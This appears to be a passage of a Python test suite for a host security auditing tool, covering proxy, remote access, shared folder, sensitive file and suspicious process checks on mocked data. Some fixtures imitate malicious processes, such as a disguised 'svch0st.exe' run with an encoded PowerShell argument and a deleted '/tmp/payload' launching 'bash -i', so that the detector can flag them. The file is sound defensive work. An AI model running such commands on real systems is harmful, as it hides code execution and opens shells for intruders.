            "  HTTPPort : 8080\n"
            "  ProxyAutoDiscoveryEnable : 0\n"
            "}\n"
        )
        with (
            patch.object(audit, "_run", return_value=scutil_output),
            patch.object(audit, "_collect_env_proxies", return_value={}),
        ):
            report = audit.audit()

        self.assertEqual(report["analysis"]["verdict"], "Suspicious")
        self.assertIn("Public IP proxy target (93.184.216.34)", report["analysis"]["triggers"])
        self.assertNotIn("winhttp_proxy", report["configuration"])


class TestRemoteAccessAudit(unittest.TestCase):
    def test_windows_audit_evaluates_rdp_smb_winrm_dcom_and_bluetooth(self):
        audit = RemoteAccessSettings()
        audit.system = "Windows"

        ps_bundle = {
            "fw_profiles": [True, True, True],
            "winrm_listeners": {"ok": True, "keys": ["Transport=HTTP"]},
            "smb2": {
                "Service": {"Status": "Running", "StartType": "Automatic"},
                "Config": {
                    "EnableSMB2Protocol": True,
                    "RequireSecuritySignature": True,
                    "EncryptData": False,
                    "RejectUnencryptedAccess": True,
                    "EnableStrictNameChecking": True,
                    "EnableAuthenticateUserSharing": False,
                    "NullSessionShares": [],
                },
                "RestrictNullSessAccess": 1,
            },
            "rsync": None,
            "upnp": {"State": "Stopped", "StartMode": "Manual"},
            "bluetooth": {
                "QuerySucceeded": True,
                "Devices": [
                    {
                        "Status": "OK",
                        "InstanceId": "USB\\VID_8087&PID_0029\\5&1",
                        "Present": True,
                        "ProblemCode": None,
                        "DriverIsSigned": True,
                    }
                ],
            },
        }
        reg_map = {
            ("HKLM", r"SYSTEM\CurrentControlSet\Control\Terminal Server", "fDenyTSConnections"): 0,
            ("HKLM", r"SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp", "UserAuthentication"): 1,
            ("HKLM", r"SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp", "MinEncryptionLevel"): 3,
            ("HKLM", r"SYSTEM\CurrentControlSet\Control\Remote Assistance", "fAllowToGetHelp"): 0,
            ("HKLM", r"SYSTEM\CurrentControlSet\Control\Lsa\pku2u", "AllowOnlineID"): 0,
            ("HKLM", r"SOFTWARE\Microsoft\Ole", "EnableDCOM"): "Y",
            ("HKLM", r"SOFTWARE\Microsoft\Ole", "LegacyAuthenticationLevel"): 5,
            ("HKLM", r"SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters", "SMB1"): 0,
            ("HKLM", r"SYSTEM\CurrentControlSet\Services\mrxsmb10", "Start"): 4,
        }

        def fake_run_raw(args):
            svc = args[2] if len(args) > 2 else ""
            if svc == "RemoteRegistry":
                return "SERVICE_NAME: RemoteRegistry\nSTART_TYPE : 4 DISABLED"
            if svc == "WinRM":
                return "SERVICE_NAME: WinRM\nSTART_TYPE : 4 DISABLED"
            if svc == "Spooler":
                return "SERVICE_NAME: Spooler\nSTATE : 1 STOPPED"
            return ""

        with (
            patch.object(audit, "_windows_ps_bundle", return_value=ps_bundle),
            patch.object(audit, "_windows_is_admin", return_value=False),
            patch.object(audit, "_windows_os_build", return_value=22631),
            patch.object(audit, "_windows_winrm_ports", return_value=[]),
            patch.object(audit, "_windows_ftp_service", return_value="Not Detected"),
            patch.object(
                audit,
                "_query_bluetooth_win32_state",
                return_value={
                    "active_radios": 1,
                    "connectable": True,
                    "discoverable": False,
                    "connected_count": 1,
                    "paired_count": 1,
                    "unauthenticated_connected": 0,
                },
            ),
            patch.object(
                audit,
                "_query_bluetooth_exposure_extras",
                return_value={
                    "nearby_sharing_everyone": False,
                    "pan_active": False,
                    "file_transfer_active": False,
                    "policy_hardened": True,
                },
            ),
            patch.object(audit, "_run_raw", side_effect=fake_run_raw),
            patch.object(audit, "_run", return_value="   NetBIOS over Tcpip. . . . . . . . : Disabled"),
            patch("secuditor.remote_access.read_registry_value", side_effect=lambda r, p, n: reg_map.get((r, p, n))),
        ):
            report = audit.audit()

        checks = report["checks"]
        self.assertEqual(checks["Remote Desktop"], "Enabled, Low Risk (Default settings)")
        self.assertEqual(checks["Remote Registry"], "Disabled")
        self.assertEqual(checks["Remote Assistance"], "Disabled")
        self.assertEqual(checks["WinRM"], "Disabled")
        self.assertEqual(checks["PowerShell Remoting"], "Disabled")
        self.assertEqual(checks["SMB1"], "Disabled")
        self.assertEqual(checks["SMB2"], "Enabled, Low Risk (Signing/Encryption enforced)")
        self.assertEqual(checks["PKU2U Authentication"], "Disabled")
        self.assertEqual(checks["DCOM"], "Enabled, Low Risk (Secured authentication)")
        self.assertEqual(checks["NetBIOS"], "Disabled")
        self.assertEqual(checks["UPnPHost"], "Stopped")
        self.assertIn("Enabled, Low Risk", checks["Bluetooth"])

    def test_linux_audit_detects_ssh_root_login_cups_and_bluetooth(self):
        audit = RemoteAccessSettings()
        audit.system = "Linux"

        with (
            patch.object(
                audit,
                "_listening_ports_and_addrs",
                return_value=({22: {"0.0.0.0"}, 631: {"127.0.0.1"}}, set()),
            ),
            patch("psutil.process_iter", return_value=[]),
            patch.object(
                audit,
                "_parse_sshd_config",
                return_value={"permitrootlogin": "yes"},
            ),
            patch("shutil.which", side_effect=lambda c: f"/usr/bin/{c}" if c == "bluetoothctl" else None),
            patch.object(audit, "_run", return_value="Controller AA:BB\n\tPowered: yes\n\tDiscoverable: yes\n"),
        ):
            report = audit.audit()

        checks = report["checks"]
        self.assertIn("High Risk", checks["SSH Service"])
        self.assertEqual(checks["Print Service (CUPS)"], "Enabled, Low Risk (Loopback only)")
        self.assertEqual(checks["Bluetooth"], "Enabled, Exposure Detected (Discoverable)")


class TestSharedFoldersAudit(unittest.TestCase):
    def test_windows_shares_skips_admin_ipc_and_counts_exposed(self):
        audit = SharedFolders()
        audit.system = "Windows"

        raw_shares = [
            {"Name": "ADMIN$", "Path": r"C:\Windows", "Description": "Remote Admin"},
            {"Name": "IPC$", "Path": "", "Description": "Remote IPC"},
            {"Name": "C$", "Path": "C:\\", "Description": "Default share"},
            {"Name": "PublicDocs", "Path": r"D:\PublicDocs", "Description": "Team docs"},
        ]

        def fake_dacl(path):
            if path == r"D:\PublicDocs":
                return ["Everyone: Read, Write"], True
            return ["BUILTIN\\Administrators: Full Control"], False

        with (
            patch.object(audit, "_windows_shares_netapi", return_value=raw_shares),
            patch.object(audit, "_windows_dacl_permissions", side_effect=fake_dacl),
        ):
            report = audit.audit()

        self.assertEqual(report["count"], 2)
        self.assertEqual(report["exposed_count"], 1)
        by_name = {s["name"]: s for s in report["shares"]}
        self.assertNotIn("ADMIN$", by_name)
        self.assertNotIn("IPC$", by_name)
        self.assertTrue(by_name["C$"]["admin_share"])
        self.assertTrue(by_name["PublicDocs"]["everyone_accessible"])

    def test_linux_parses_samba_and_nfs_exports(self):
        audit = SharedFolders()
        audit.system = "Linux"

        smb_conf = (
            "[global]\nworkgroup = WORKGROUP\n"
            "[shared]\npath = /srv/shared\ncomment = Team share\nguest ok = yes\nread only = no\n"
        )
        exports_txt = "/srv/nfs *(rw,sync,no_root_squash)\n"
        real_open = builtins.open

        def fake_open(path, *args, **kwargs):
            if path == "/etc/samba/smb.conf":
                return io.StringIO(smb_conf)
            if path == "/etc/exports":
                return io.StringIO(exports_txt)
            return real_open(path, *args, **kwargs)

        with (
            patch("shutil.which", return_value=None),
            patch("builtins.open", side_effect=fake_open),
            patch.object(audit, "_linux_samba_active", return_value=True),
            patch.object(audit, "_posix_path_permissions", return_value=(["POSIX mode: 0o755"], False)),
        ):
            report = audit.audit()

        self.assertEqual(report["count"], 2)
        self.assertEqual(report["exposed_count"], 2)
        protocols = {s["name"]: s["protocol"] for s in report["shares"]}
        self.assertEqual(protocols["shared"], "SMB")
        self.assertEqual(protocols["/srv/nfs"], "NFS")


class TestGatewayDiscoveryAudit(unittest.TestCase):
    def test_vendor_oui_virtual_mac_and_classification(self):
        audit = GatewayDiscovery()
        self.assertEqual(audit.lookup_vendor("90-6C-AC-11-22-33"), "Fortinet (Firewall)")
        self.assertEqual(audit.lookup_vendor("02:11:22:33:44:55"), "Virtual/Software MAC")
        self.assertEqual(
            audit.lookup_vendor("00:00:0C:AA:BB:CC", fingerprint_text="Cisco ASA"),
            "Cisco Systems (Firewall)",
        )
        with patch.object(audit, "_lookup_system_oui", return_value=None):
            self.assertEqual(
                audit.lookup_vendor("00:11:22:33:44:55", ping_reply="Reply from 192.168.1.1: bytes=32 time=1ms TTL=64"),
                "Likely Linux/Unix device",
            )

    def test_detect_gateway_device_offline_mocked(self):
        audit = GatewayDiscovery()
        audit.system = "Windows"

        with (
            patch.object(audit, "get_default_gateway", return_value={"IPv4": "192.168.1.1", "IPv6": None}),
            patch.object(audit, "ping_device", return_value="Reply from 192.168.1.1: bytes=32 time=1ms TTL=64"),
            patch.object(audit, "get_mac_from_arp", return_value="90:6c:ac:aa:bb:cc"),
            patch.object(audit, "check_http_access", return_value=("HTTPS Responding (Self-Signed/Untrusted Cert)", "FortiGate")),
            patch.object(audit, "_active_interface_info", return_value=("192.168.1.50", "192.168.1.0/24", "1500 bytes")),
            patch.object(audit, "detect_management_ports", return_value="HTTPS (443)"),
            patch.object(audit, "get_external_ip", return_value="93.184.216.34"),
            patch.object(audit, "get_proxy_configuration", return_value="No Proxy Detected"),
            patch.object(audit, "detect_vpn", return_value="Not Detected"),
        ):
            report = audit.audit()

        self.assertEqual(report["gateway"]["ip"], "192.168.1.1")
        self.assertEqual(report["gateway"]["vendor"], "Fortinet (Firewall)")
        self.assertEqual(report["gateway"]["network_cidr"], "192.168.1.0/24")
        self.assertEqual(report["gateway"]["mtu"], "1500 bytes")
        self.assertEqual(report["exposure"]["management_ports"], "HTTPS (443)")
        self.assertEqual(report["connectivity"]["nat"], "Detected")
        self.assertEqual(report["connectivity"]["public_ip"], "93.184.216.34")


class TestSensitivePathsAudit(unittest.TestCase):
    def test_classify_posix_permissions_and_rdp_inspection(self):
        import tempfile

        audit = SensitivePaths()
        audit.system = "Linux"

        with patch("os.lstat", return_value=types.SimpleNamespace(st_mode=0o100644)):
            lvl, lbl = audit.inspect_acl("/home/alice/.ssh/id_rsa")
            self.assertEqual(lvl, "exposed")
            self.assertIn("World-readable", lbl)
            risk, cat, _ = audit._classify_file("/home/alice/.ssh/id_rsa", lvl, lbl)
            self.assertEqual((risk, cat), ("High", "Credentials & Keys"))

        with patch("os.lstat", return_value=types.SimpleNamespace(st_mode=0o100640)):
            lvl, lbl = audit.inspect_acl("/home/alice/.aws/credentials")
            self.assertEqual(lvl, "shared")
            self.assertIn("Group-accessible", lbl)

        with patch("os.lstat", return_value=types.SimpleNamespace(st_mode=0o100600)):
            lvl, lbl = audit.inspect_acl("/home/alice/.env")
            self.assertEqual(lvl, "private")
            risk, cat, _ = audit._classify_file("/home/alice/.env", lvl, lbl)
            self.assertEqual((risk, cat), ("Medium", "Config & Secret"))

        with tempfile.TemporaryDirectory() as tmpdir:
            default_rdp = os.path.join(tmpdir, "Default.rdp")
            with open(default_rdp, "w", encoding="utf-8") as f:
                f.write("screen mode id:i:2\n")
            self.assertTrue(audit._inspect_rdp_file(default_rdp)["skip"])

            saved_rdp = os.path.join(tmpdir, "server.rdp")
            with open(saved_rdp, "w", encoding="utf-8") as f:
                f.write("full address:s:10.0.0.5\npassword 51:b:01000000\n")
            info = audit._inspect_rdp_file(saved_rdp)
            self.assertFalse(info["skip"])
            self.assertTrue(info["has_password"])
            self.assertEqual(info["note"], "Saved password")

    def test_search_for_copies_skips_dev_dirs_benign_files_and_ranks_findings(self):
        import tempfile

        audit = SensitivePaths()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.makedirs(os.path.join(tmpdir, "node_modules"))
            with open(os.path.join(tmpdir, "node_modules", "ignored.env"), "w", encoding="utf-8") as f:
                f.write("SECRET=1\n")
            with open(os.path.join(tmpdir, "thumbs.db"), "w", encoding="utf-8") as f:
                f.write("benign\n")
            env_path = os.path.join(tmpdir, "app.env")
            with open(env_path, "w", encoding="utf-8") as f:
                f.write("KEY=1\n")
            rdp_path = os.path.join(tmpdir, "prod.rdp")
            with open(rdp_path, "w", encoding="utf-8") as f:
                f.write("full address:s:10.0.0.10\npassword 51:b:deadbeef\n")

            with (
                patch.object(audit, "check_sensitive_targets", return_value=[]),
                patch.object(audit, "inspect_acl", return_value=("private", "Private")),
            ):
                report = audit.audit(check_dirs=[tmpdir])

        self.assertEqual(report["summary"]["total_count"], 2)
        self.assertEqual(report["summary"]["high"], 1)
        self.assertEqual(report["summary"]["medium"], 1)
        self.assertEqual(report["findings"][0]["target"], rdp_path)
        self.assertEqual(report["findings"][0]["risk"], "High")
        self.assertEqual(report["findings"][1]["target"], env_path)
        self.assertEqual(report["findings"][1]["risk"], "Medium")

    def test_temp_db_noise_and_ephemeral_test_dirs_filtered(self):
        import tempfile

        audit = SensitivePaths()
        with tempfile.TemporaryDirectory() as root:
            temp_root = os.path.join(root, "Temp")
            os.makedirs(os.path.join(temp_root, "pytest-of-User", "pytest-1"))
            os.makedirs(os.path.join(temp_root, "tmp__zz6avo"))
            os.makedirs(os.path.join(temp_root, "AppCache"))

            # Ephemeral test dirs should be skipped completely
            with open(os.path.join(temp_root, "pytest-of-User", "pytest-1", "a.db"), "w") as f:
                f.write("x")
            with open(os.path.join(temp_root, "tmp__zz6avo", "b.db"), "w") as f:
                f.write("x")
            # Private .db in Temp should be skipped; Exposed .db in Temp MUST be kept
            priv_db = os.path.join(temp_root, "AppCache", "cache.db")
            exp_db = os.path.join(temp_root, "AppCache", "exposed.db")
            env_file = os.path.join(temp_root, "AppCache", "leaked.env")
            for p in (priv_db, exp_db, env_file):
                with open(p, "w") as f:
                    f.write("x")

            def fake_acl(path):
                if os.path.basename(path) == "exposed.db":
                    return "exposed", "Exposed: Everyone"
                return "private", "Private"

            with (
                patch.object(audit, "check_sensitive_targets", return_value=[]),
                patch.object(audit, "inspect_acl", side_effect=fake_acl),
            ):
                report = audit.audit(check_dirs=[temp_root])

        targets = [f["target"] for f in report["findings"]]
        self.assertEqual(len(targets), 2)
        self.assertIn(exp_db, targets)
        self.assertIn(env_file, targets)
        self.assertNotIn(priv_db, targets)


class TestSuspiciousProcessesAudit(unittest.TestCase):
    def test_windows_risk_threshold_60_and_tree_card_format(self):
        audit = SuspiciousProcesses()
        audit.system = "Windows"

        class FakeProc:
            def __init__(self, pid, name, cmdline, exe_path, parent_name=None):
                self.pid = pid
                self.info = {"pid": pid, "name": name, "cmdline": cmdline}
                self._exe = exe_path
                self._parent_name = parent_name

            def exe(self):
                return self._exe

            def parent(self):
                if not self._parent_name:
                    return None
                return types.SimpleNamespace(
                    name=lambda: self._parent_name,
                    create_time=lambda: 100.0,
                )

            def create_time(self):
                return 200.0

            def children(self):
                return []

            def memory_maps(self):
                return []

        bad_proc = FakeProc(
            pid=4321,
            name="svch0st.exe",
            cmdline=["svch0st.exe", "-enc", "SQBFAFgA"],
            exe_path=r"C:\Users\alice\Downloads\svch0st.exe",
        )
        benign_proc = FakeProc(
            pid=1000,
            name="notepad.exe",
            cmdline=["notepad.exe"],
            exe_path=r"C:\Windows\System32\notepad.exe",
        )

        with (
            patch("psutil.process_iter", return_value=[bad_proc, benign_proc]),
            patch("psutil.net_connections", return_value=[]),
            patch.object(
                audit,
                "_preload_windows_persistence",
                return_value=({}, set(), set(), set(), set()),
            ),
            patch.object(
                audit,
                "_preload_windows_scheduled_tasks",
                return_value={},
            ),
            patch.object(
                audit,
                "_windows_file_attrs_and_drive",
                return_value=(False, False, "C:", False),
            ),
            patch.object(
                audit,
                "_windows_motw_zone",
                side_effect=lambda p: "3" if "svch0st" in str(p).lower() else None,
            ),
            patch(
                "os.stat",
                return_value=os.stat_result((0o100644, 0, 0, 1, 0, 0, 100_000, 0, 0, 0)),
            ),
            patch.object(
                audit,
                "_path_matches_prefixes",
                side_effect=lambda p, prefs: bool(p)
                and any(
                    str(p).lower().startswith(str(pref).lower().rstrip("\\") + "\\")
                    or str(p).lower() == str(pref).lower()
                    for pref in prefs
                ),
            ),
            patch.object(
                audit,
                "_batch_verify_signatures",
                return_value={
                    os.path.normcase(r"C:\Users\alice\Downloads\svch0st.exe"): (
                        "NotSigned",
                        "",
                    ),
                    os.path.normcase(r"C:\Windows\System32\notepad.exe"): (
                        "Valid",
                        "Microsoft Windows",
                    ),
                },
            ),
            patch.object(audit, "_is_process_elevated", return_value=False),
            patch.object(audit, "_file_entropy", return_value=None),
        ):
            report = audit.audit()

        self.assertEqual(report["threshold"], 60)
        self.assertEqual(report["summary"]["flagged_count"], 1)
        self.assertEqual(report["summary"]["high"], 1)
        finding = report["findings"][0]
        self.assertEqual(finding["name"], "svch0st.exe")
        self.assertGreaterEqual(finding["risk"], 90)
        self.assertEqual(finding["risk_tier"], "High")

        rendered = SuspiciousProcesses.format_report(report)
        self.assertIn("Suspicious Processes Detected: 1  (High: 1)", rendered)
        self.assertIn(f"[ High | Risk {finding['risk']} ] svch0st.exe (PID: 4321)", rendered)
        self.assertIn("Path: C:\\Users\\alice\\Downloads\\svch0st.exe", rendered)
        self.assertIn("Findings:", rendered)

    def test_linux_deleted_root_binary_in_tmp_flagged_and_clean_format(self):
        audit = SuspiciousProcesses()
        audit.system = "Linux"

        class FakeLinuxProc:
            def __init__(self):
                self.pid = 7777
                self.info = {
                    "pid": 7777,
                    "name": "payload",
                    "cmdline": ["/tmp/payload", "bash", "-i"],
                }

            def exe(self):
                return "/tmp/payload (deleted)"

            def parent(self):
                return types.SimpleNamespace(name=lambda: "nginx")

            def children(self):
                return []

            def memory_maps(self):
                return []

            def uids(self):
                return types.SimpleNamespace(effective=0)

        with (
            patch("psutil.process_iter", return_value=[FakeLinuxProc()]),
            patch("psutil.net_connections", return_value=[]),
            patch.object(audit, "_preload_posix_persistence", return_value=set()),
            patch.object(audit, "_file_entropy", return_value=None),
        ):
            report = audit.audit()

        self.assertEqual(report["summary"]["flagged_count"], 1)
        finding = report["findings"][0]
        self.assertEqual(finding["name"], "payload")
        self.assertGreaterEqual(finding["risk"], 60)
        self.assertIn("Deleted executable on disk", finding["reasons"])
        self.assertIn("Root process running from suspicious location", finding["reasons"])

        self.assertEqual(
            SuspiciousProcesses.format_report({"findings": []}),
            "No suspicious activity detected",
        )


class TestSummaryReport(unittest.TestCase):
    def test_build_and_format_summary_report_windows_and_linux(self):
        from datetime import datetime
        from secuditor.summary_report import (
            build_summary_report,
            format_summary_report,
        )

        win_results = {
            "system_settings": {"system": {"hostname": "CORE-DEV64", "platform": "Windows"}},
            "endpoint_security": {
                "platform": "Windows",
                "hostname": "CORE-DEV64",
                "checks": {
                    "Windows Defender": ["Windows Defender (Inactive)"],
                    "Endpoint Protection": ["AVG Antivirus (Active)"],
                    "Host-based Firewall": "AVG Antivirus (On)",
                    "Auto Screen Lock": "Default (Sleep lock enabled)",
                    "UAC Elevation": "Prompt for consent (Non-Windows binaries)",
                    "Core Isolation": "Enabled",
                    "UEFI Secure Boot": "Enabled",
                    "System Restore": "Disabled",
                    "BitLocker Drive Encryption": "Disabled",
                },
            },
            "gateway_discovery": {
                "gateway": {"ip": "192.168.1.1", "vendor": "Fortinet (Firewall)"},
                "exposure": {"management_ports": "HTTPS (443)"},
            },
            "domain_settings": {
                "platform": "Windows",
                "affiliation": {"status": "detected", "value": {"type": "workgroup or standalone", "name": "WORKGROUP"}},
                "laps": {"status": "unknown", "value": None},
                "ntlm_policy": {"status": "detected", "value": {"verdict": "Moderate, NTLMv2 is used but not enforced"}},
            },
            "password_policy": {
                "settings": {
                    "minimum_length": {"value": 0, "status": "detected"},
                    "password_required": {"value": False, "status": "detected"},
                    "lockout_threshold": {"value": 10, "status": "detected"},
                }
            },
            "remote_access": {
                "platform": "Windows",
                "checks": {
                    "Bluetooth": "Disabled (Hardware disabled)",
                    "PowerShell Remoting": "Disabled",
                    "RPC Print Spooler": "Enabled, Low Risk (Restricted access)",
                    "SMB1": "Disabled",
                    "SMB2": "Enabled, Moderate Risk (Signing/Encryption not required)",
                    "FTP Service": "Not Detected",
                    "DCOM": "Enabled, Hardened by Patch",
                    "WinRM": "Enabled, Low Risk (No port listeners)",
                    "Remote Desktop": "Disabled",
                },
            },
            "shared_folders": {"count": 2, "exposed_count": 1},
            "sensitive_paths": {"summary": {"total_count": 2, "high": 0, "medium": 0, "low": 2}},
            "suspicious_proxy": {"analysis": {"verdict": "Not Detected"}},
            "ssl_interception": {"verdict": "Not Detected"},
            "suspicious_processes": {"summary": {"flagged_count": 1}},
        }

        summary = build_summary_report(
            win_results, timestamp=datetime(2026, 11, 27, 10, 35, 41)
        )
        self.assertEqual(summary["hostname"], "CORE-DEV64")
        self.assertEqual(summary["counts"]["fail"], 6)
        self.assertGreater(summary["counts"]["pass"], 15)

        by_elem = {r["element"]: r for r in summary["rows"]}
        self.assertEqual(by_elem["Endpoint Protection"]["result"], "Pass")
        self.assertEqual(by_elem["System Restore"]["result"], "Fail")
        self.assertIn("T1490", by_elem["System Restore"]["mitre"])
        self.assertEqual(by_elem["Shared Folders"]["result"], "Fail")
        self.assertEqual(by_elem["Suspicious Activity"]["result"], "Fail")
        self.assertIn("T1055", by_elem["Suspicious Activity"]["mitre"])

        table = format_summary_report(summary)
        self.assertIn("Summary Report", table)
        self.assertIn("CORE-DEV64", table)
        self.assertIn("2026-11-27 10:35:41", table)
        self.assertIn("MITRE ATT&CK", table)
        self.assertIn("T1055 (Process Anomaly)", table)

        # Linux standalone (Kali-like) + hardened complexity check
        lin_results = {
            "endpoint_security": {
                "platform": "Linux",
                "hostname": "kalitest",
                "checks": {
                    "Mandatory Access Control": "AppArmor (Enabled)",
                    "Host-based Firewall": "nftables (Off)",
                    "UEFI Secure Boot": "Disabled",
                    "Disk Encryption": "Not Detected",
                },
            },
            "domain_settings": {
                "platform": "Linux",
                "affiliation": {
                    "status": "detected",
                    "value": {"type": "Local (Standalone)", "name": "kalitest"},
                },
            },
            "password_policy": {
                "settings": {
                    "minimum_length": {"value": None, "status": "unknown"},
                    "complexity": {"value": False, "status": "detected"},
                    "password_required": {"value": True, "status": "detected"},
                    "lockout_threshold": {"value": None, "status": "unknown"},
                }
            },
        }
        lin_summary = build_summary_report(lin_results)
        lin_by_elem = {r["element"]: r for r in lin_summary["rows"]}
        self.assertEqual(lin_by_elem["Host-based Firewall"]["result"], "Fail")
        self.assertEqual(lin_by_elem["Host-based Firewall"]["reference"], "nftables")
        self.assertEqual(lin_by_elem["Boot Security Layer"]["result"], "Fail")
        self.assertEqual(lin_by_elem["Domain Settings"]["result"], "Pass")
        self.assertEqual(lin_by_elem["Domain Settings"]["reference"], "Local (Standalone)")
        self.assertEqual(lin_by_elem["Password Policy"]["result"], "Fail")
        self.assertEqual(lin_by_elem["Password Policy"]["status"], "Minimal")
        self.assertEqual(lin_by_elem["Password Policy"]["reference"], "Local (Standalone)")

        # Hardened Linux password policy (PAM pwquality list + faillock) -> Strong / Pass
        lin_results["password_policy"]["settings"]["minimum_length"] = {"value": 12, "status": "detected"}
        lin_results["password_policy"]["settings"]["complexity"] = {
            "value": [{"file": "/etc/pam.d/common-password", "configuration": "password requisite pam_pwquality.so minlen=12"}],
            "status": "partially_detected",
        }
        lin_results["password_policy"]["settings"]["lockout_threshold"] = {"value": 5, "status": "detected"}
        hardened_summary = build_summary_report(lin_results)
        hardened_by_elem = {r["element"]: r for r in hardened_summary["rows"]}
        self.assertEqual(hardened_by_elem["Password Policy"]["result"], "Pass")
        self.assertEqual(hardened_by_elem["Password Policy"]["status"], "Strong")

    def test_linux_domain_standalone_and_pam_default_policy(self):
        # 1. DomainAudit Linux standalone (even with Fedora-style 'sss' in nsswitch.conf but no sssd.conf)
        dom_audit = DomainAudit()
        dom_audit.system = "Linux"
        nss_standalone = "passwd: sss files systemd\ngroup: sss files systemd\n"
        real_open = builtins.open

        def fake_dom_open(path, *args, **kwargs):
            if path == "/etc/nsswitch.conf":
                return io.StringIO(nss_standalone)
            return real_open(path, *args, **kwargs)

        with (
            patch("shutil.which", return_value=None),
            patch("os.path.isfile", side_effect=lambda p: p == "/etc/nsswitch.conf"),
            patch("builtins.open", side_effect=fake_dom_open),
            patch.object(dom_audit, "_linux_users"),
            patch.object(dom_audit, "_linux_ntp"),
        ):
            dom_report = dom_audit.audit()
        self.assertEqual(dom_report["affiliation"]["status"], "detected")
        self.assertEqual(dom_report["affiliation"]["value"]["type"], "Local (Standalone)")

        # 2. PasswordPolicy Linux: default Kali PAM (no pwquality) -> complexity False; inline minlen parsed
        pwd_audit = PasswordPolicy()
        pwd_audit.system = "Linux"
        fake_pam_files = {
            "/etc/login.defs": "# PASS_MIN_LEN obsolete\nPASS_MAX_DAYS 99999\n",
            "/etc/pam.d/common-password": "password [success=1 default=ignore] pam_unix.so obscure yescrypt\n",
        }

        def fake_pwd_open(path, *args, **kwargs):
            if path in fake_pam_files:
                return io.StringIO(fake_pam_files[path])
            raise OSError("not found")

        with (
            patch("builtins.open", side_effect=fake_pwd_open),
            patch("glob.glob", return_value=[]),
            patch("shutil.which", return_value=None),
        ):
            kali_pwd = pwd_audit.audit()
        self.assertIs(kali_pwd["settings"]["complexity"]["value"], False)
        self.assertEqual(kali_pwd["settings"]["complexity"]["status"], "detected")

        # Inline minlen on pam_pwquality.so
        fake_pam_files["/etc/pam.d/common-password"] = (
            "password requisite pam_pwquality.so retry=3 minlen=14\n"
        )
        with (
            patch("builtins.open", side_effect=fake_pwd_open),
            patch("glob.glob", return_value=[]),
            patch("shutil.which", return_value=None),
        ):
            pwq_pwd = pwd_audit.audit()
        self.assertEqual(pwq_pwd["settings"]["minimum_length"]["value"], 14)
        self.assertIsInstance(pwq_pwd["settings"]["complexity"]["value"], list)

    def test_v245_lite_sync_improvements(self):
        """Verify v2.4.5 parity updates across Windows Server, SSL proxy, ACL bits, SYSVOL, and LOLBins."""
        import tempfile
        from secuditor.summary_report import build_summary_report

        # 1. SystemSettings: Windows Server & LTSC edition mapping
        sys_audit = SystemSettings()
        sys_audit.system = "Windows"
        reg_server = {
            "ProductName": "Windows Server 2025",
            "EditionID": "ServerDatacenterCor",
            "DisplayVersion": "24H2",
            "CurrentBuildNumber": "26100",
        }
        with patch(
            "secuditor.system_settings.read_registry_value",
            side_effect=lambda _r, _p, name: reg_server.get(name),
        ):
            self.assertEqual(
                sys_audit._windows_os_name(),
                "Windows Server 2025 (Datacenter (Server Core)) (24H2)",
            )

        # 2. EndpointSecurity: Windows Server EDR service detection & manage-bde BitLocker fallback
        end_audit = SecurityAudit()
        end_audit.system = "Windows"
        with (
            patch("secuditor.endpoint_security.is_windows_server", return_value=True),
            patch.object(end_audit, "_windows_ps_bundle", return_value={"defender": {}}),
            patch.object(
                end_audit,
                "_detect_server_edr_services",
                return_value=[("CrowdStrike Falcon", True)],
            ),
            patch.object(end_audit, "_windows_bitlocker_manage_bde", return_value="Enabled"),
            patch.object(end_audit, "_windows_firewall_managed_by", return_value={"managed": False, "product_name": None}),
            patch.object(end_audit, "_windows_firewall_state", return_value="On"),
            patch.object(end_audit, "_windows_auto_screen_lock", return_value="Default"),
            patch.object(end_audit, "_windows_macro_policy", return_value=["Default"]),
            patch.object(end_audit, "_windows_defender_asr", return_value="Not Configured"),
            patch.object(end_audit, "_windows_uac", return_value="Default"),
            patch.object(end_audit, "_windows_anonymous_access", return_value="Restricted"),
            patch.object(end_audit, "_windows_efs_scan", return_value="No encrypted files"),
            patch.object(end_audit, "_windows_system_restore", return_value="Disabled"),
            patch.object(end_audit, "_run", return_value=""),
            patch("secuditor.endpoint_security.read_registry_value", return_value=None),
        ):
            end_report = end_audit.audit()
        self.assertEqual(
            end_report["checks"]["Endpoint Protection"],
            ["CrowdStrike Falcon (Active)"],
        )
        self.assertEqual(end_report["checks"]["BitLocker Drive Encryption"], "Enabled")

        # 3. RemoteAccess: PKU2U absent -> Disabled (Default), RDP GPO precedence, Server WinRM default
        rem_audit = RemoteAccessSettings()
        with patch("secuditor.remote_access.read_registry_value", return_value=None):
            self.assertEqual(rem_audit._windows_check_pku2u(), "Disabled (Default)")

        with patch("secuditor.remote_access.is_windows_server", return_value=True):
            verdict = rem_audit._winrm_verdict(
                {"status": "Enabled", "running": True},
                {"http": False, "https": False, "unknown": True},
                [5985],
                "Medium",
                encrypted=True,
            )
        self.assertEqual(
            verdict,
            "Enabled, Moderate Risk (Server default HTTP 5985, encrypted)",
        )
        self.assertEqual(
            rem_audit._evaluate_smb2_service_verdict({
                "Service": {"Status": "Running", "StartType": "Automatic"},
                "Config": {
                    "EnableSMB2Protocol": True,
                    "RequireSecuritySignature": False,
                    "EncryptData": False,
                    "RejectUnencryptedAccess": True,
                    "EnableStrictNameChecking": True,
                    "EnableAuthenticateUserSharing": False,
                    "NullSessionShares": [],
                },
                "ClientSigningRequired": True,
            }),
            "Enabled, Moderate Risk (Server signing optional; Client signing enforced)",
        )

        # 4. SSLInterception: uncached OS root store verified by certifi -> Not Detected; proxy parse
        ssl_audit = SSLInterception(host="example.com", port=443)
        self.assertEqual(
            ssl_audit._parse_proxy_host_port("http=10.0.0.1:8080;https=proxy.corp:3128"),
            ("proxy.corp", 3128),
        )
        cert_der = TestSSLInterceptionAudit._build_test_der(
            "DigiCert Inc", "example.com"
        )
        stage1_calls = {"n": 0}

        def fake_fetch(host, port, context, connect_host=None, proxy=None):
            stage1_calls["n"] += 1
            if stage1_calls["n"] == 1:
                raise ssl.SSLCertVerificationError("unable to get local issuer certificate")
            return cert_der, "TLSv1.3", "93.184.216.34"

        with (
            patch.object(ssl_audit, "_get_configured_https_proxy", return_value=(None, False)),
            patch.object(ssl_audit, "_fetch_peer_cert", side_effect=fake_fetch),
            patch.object(ssl_audit, "_verify_public_chain", return_value=True),
        ):
            ssl_res = ssl_audit.audit()
        self.assertEqual(ssl_res["verdict"], "Not Detected")
        self.assertFalse(ssl_res["ssl_interception_detected"])
        self.assertIn("uncached", ssl_res["interception_reason"].lower())

